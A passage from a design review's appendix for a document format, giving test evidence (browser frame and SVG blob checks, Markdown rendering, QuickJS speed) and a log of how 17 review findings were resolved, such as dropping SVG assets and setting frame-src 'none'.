|---|---|---|---|
| Frame navigation (REV-02) | `/tmp/claude-0/s/101418833155/scratchpad/review/nav2.mjs` | Chromium 158.0.8127.88, Playwright, headless | Canary hit with no host CSP and with the `tavola-csp.json` set; no hit with `frame-src 'none'` |
| SVG `blob:` as a document (REV-01) | `/tmp/claude-0/s/101418833155/scratchpad/review/nav.mjs` | Same | Script ran in origin `http://127.0.0.1:8813` and read `localStorage`, with and without a strict host CSP |
| Markdown display (REV-09) | `/tmp/claude-0/s/101418833155/scratchpad/review/md.mjs` | commonmark.js, markdown-it 14 | Id comments and base64 visible with markdown-it defaults; front matter as text in commonmark.js |
| Core speed (REV-05) | `/tmp/claude-0/s/101418833155/scratchpad/review/qjs.mjs` | Node 22, quickjs-emscripten 0.32.0 | 123.6 ms in V8, 1,916.1 ms in QuickJS |
| Example asset | Python `hashlib` | Python 3 | 95 bytes; SHA-256 matches the header; PNG 40 × 12 px |
| Example figures | Manual sums | — | All prose figures match the dataset |

Limits of the tests:

- The browser tests ran only in Chromium, and Playwright opened the `blob:` URL in place of a real context menu. Firefox and WebKit can differ.
- The speed test used QuickJS in V8's WebAssembly, not Javy on wazero or wasmtime.

## Resolution log (moved from the architecture README)

This review of commit `90a9630` made 17 findings. Revision 2 accepts all of them and rejects none. The last list explains four changes and two choices inside REV-16.

### Resolutions

| ID | Severity | Status | Resolution |
|---|---|---|---|
| REV-01 | Critical | Accepted | No SVG assets; Mermaid output becomes a checked scene or PNG; no `blob:` SVG; magic-byte check; channel L18. |
| REV-02 | High | Accepted | `frame-src 'none'` in every policy; restricted mode without it; a start-up probe. |
| REV-03 | High | Accepted | The full SEC §6.8 table plus five carriers. A strict signature line grammar. |
| REV-04 | High | Accepted | New precedence rule and rules index; `string` on `x` for `line`; must-pass example; void text marked. |
| REV-05 | High | Accepted | Go and Python wrap one native binary; a body byte limit; EXP-18 changed; EXP-06 first. |
| REV-06 | High | Accepted | Core module everywhere; the pin hashes the published module; fuel moves to 1.x. |
| REV-07 | Medium | Accepted with change | Hash check, request interception, no `pull_request_target` or secrets, a "does not cover" line. |
| REV-08 | Medium | Accepted | No signer names in M1; trusted events only; a "does not cover" line; C05 reason corrected. |
| REV-09 | Medium | Accepted with change | markdown-it in EXP-02; plain mode draws checked `mermaid`; two fixes; citations carry id and slug. |
| REV-10 | Medium | Accepted | `date` required; `meta.self-describing`; default model in M1; the policy question became U11. |
| REV-11 | Medium | Accepted with change | One signature scheme; local extension install; no fuel, Wasm hosts or `enhanced`; layout override later restored by U12. |
| REV-12 | Medium | Accepted | Tables, conflict log and experiment detail moved out; short "Why" lists; rules index. |
| REV-13 | Medium | Accepted with change | Role owners; O10 due in M0; embedded assets only; O11 and O12. Q3 became U10. |
| REV-14 | Medium | Accepted | W21, block style, `mermaid` example first, marker position rule, two deck-fit warnings. |
| REV-15 | Medium | Accepted | `description` under the H1; "Document info"; the agent view is the only agent input. |
| REV-16 | Low | Accepted | All ten items, for example 22 MiB of assets, a pie chart in the example and the M3 split. |
| REV-17 | Low | Accepted | All six items. |

### Changes to the recommendations

- **REV-07.** The review keeps the `enhanced` profile with a staleness rule. REV-11 moves that profile to 1.x, so its staleness rule moves with it. v1 ships `static` only.
- **REV-09.** A URL holds one fragment. Thus the citation object carries both the id and the slug, and each link uses one.
- **REV-11.** The user chose optional signatures in v1 (U6), so v1 ships one scheme and reserves the C2PA label. The user also put the layout override in v1 (U12).
- **REV-13.** REV-03, REV-07 and REV-08 decide three of the five absent decisions. O11 and O12 hold the other two.
- **REV-16, item 7.** The example uses a `pie` chart, and it keeps a logo asset so that the must-pass case tests the asset section.
- **REV-16, item 8.** The review asks only for a rule. The lenient rule protects the assets from editor settings.
